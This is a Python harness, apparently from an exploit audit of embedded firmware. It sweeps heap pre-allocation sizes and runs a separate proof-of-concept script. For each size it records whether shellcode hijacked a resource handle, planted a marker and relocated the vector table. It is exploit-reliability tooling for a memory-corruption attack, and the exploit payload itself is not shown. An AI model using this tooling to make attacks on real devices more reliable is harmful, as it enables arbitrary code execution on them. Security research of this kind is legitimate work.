#!/usr/bin/env python3
"""Sweep a live main-heap allocation before D2 and classify the D6 outcome.

This is the stability experiment behind `AUDIT.md` §R.  The artifact is built
for `buf = 0x20014f70`; `--pre-alloc N` adds an N-byte live allocation to the
main heap before D2, which is how a real allocation outside the model (a BLE
connection context, an app buffer) would move `buf`.

For every N the script records:

  * the address D6 actually used for the 0x1400 buffer (from the read log);
  * the word left in `*0x2007ad60` (the hijacked resource handle);
  * whether shellcode/marker/VTOR ran, whether it reset, and how many
    resource and slot/Pp writes happened.

A pass needs marker+VTOR and zero slot/Pp writes.  A failure must still leave
`Pp` and the active slot untouched.

Usage (from this directory):

    PYTHONPATH=/tmp/opencode/pylibs python3 heap_sweep.py \
        /tmp/opencode/stage-ram-freed.bin \
        /tmp/opencode/payload_patched.bin /tmp/opencode/boot_sram.bin
"""

from __future__ import annotations

import re
import subprocess
import sys

VALUES = [0, 0x8, 0x10, 0x20, 0x40, 0x100, 0x400, 0x800, 0xB40, 0xB50,
          0xB58, 0xB60, 0xB80, 0xC00, 0x1000, 0x2000, 0x3000, 0x4000,
          0x5000, 0x5800, 0x6000, 0x8000]


def run(stage: str, payload: str, snapshot: str, n: int,
        any_shift: bool = False) -> dict:
    cmd = [sys.executable, "poc_full_bss.py", stage, "x", payload, snapshot,
           "--ram-image", "--pre-alloc", str(n)]
    if any_shift:
        cmd.append("--ram-any")
    proc = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
    out = proc.stdout
    read = re.search(
        r"read part=\S+ off=0x1009 dst=0x([0-9a-f]+) len=0x(65e10)", out)
    handle = re.search(r"\*0x2007ad60 = 0x([0-9a-f]+)", out)
    res = re.search(r"resource writes: (\d+)", out)
    stop = re.search(r"stop pc=0x([0-9a-f]+)", out)
    return {
        "buf": int(read.group(1), 16) if read else None,
        "handle": int(handle.group(1), 16) if handle else None,
        "marker": "RAM marker 0x2007cf00 = 0x600dc0de" in out,
        "vtor": "RAM VTOR 0xe000ed08 = 0x20060080" in out,
        "reset": "reset requested: True" in out,
        "res": int(res.group(1)) if res else None,
        "pp_ok": "Pp untouched=True" in out,
        "slots": "slot writes=0" in out,
        "pass": "RAM handoff: PASS" in out,
        "stop": int(stop.group(1), 16) if stop else None,
    }


def classify(r: dict) -> str:
    if r["pass"]:
        return "hijack"
    if r["buf"] is None:
        return "early abort"
    if r["handle"] == 0:
        return "null handle"
    if r["reset"]:
        return "reset"
    if r["res"] not in (None, 1, 2):
        return "resource write"
    if r["stop"] == 0x0FF00000:
        return "returned"
    return "fault"


def main(argv: list[str]) -> int:
    any_shift = "--any" in argv
    rest = [a for a in argv[1:] if a != "--any"]
    stage = rest[0] if len(rest) > 0 else "/tmp/opencode/stage-ram-freed.bin"
    payload = rest[1] if len(rest) > 1 else "/tmp/opencode/payload_patched.bin"
    snapshot = rest[2] if len(rest) > 2 else "/tmp/opencode/boot_sram.bin"

    print(f"{'pre':>8} {'buf':>10} {'handle':>10} {'res':>3} {'class':<14} "
          f"{'Pp/active safe'}")
    bad = 0
    results = []
    for n in VALUES:
        r = run(stage, payload, snapshot, n, any_shift)
        results.append(r)
        safe = r["pp_ok"] and r["slots"]
        bad += 0 if safe else 1
        print(f"0x{n:06x} "
              f"{('0x%08x' % r['buf']) if r['buf'] else '        ?':>10} "
              f"{('0x%08x' % r['handle']) if r['handle'] is not None else '        ?':>10} "
              f"{str(r['res']):>3} {classify(r):<14} "
              f"{'yes' if safe else 'NO'}")
    print()
    print(f"unsafe outcomes: {bad}")
    if any_shift:
        read_cases = [r for r in results if r["buf"] is not None]
        missed = sum(1 for r in read_cases if not r["pass"])
        print(f"shift-tolerant stage misses: {missed} "
              f"(of {len(read_cases)} cases that reached the read)")
        return 0 if bad == 0 and missed == 0 else 1
    return 0 if bad == 0 else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
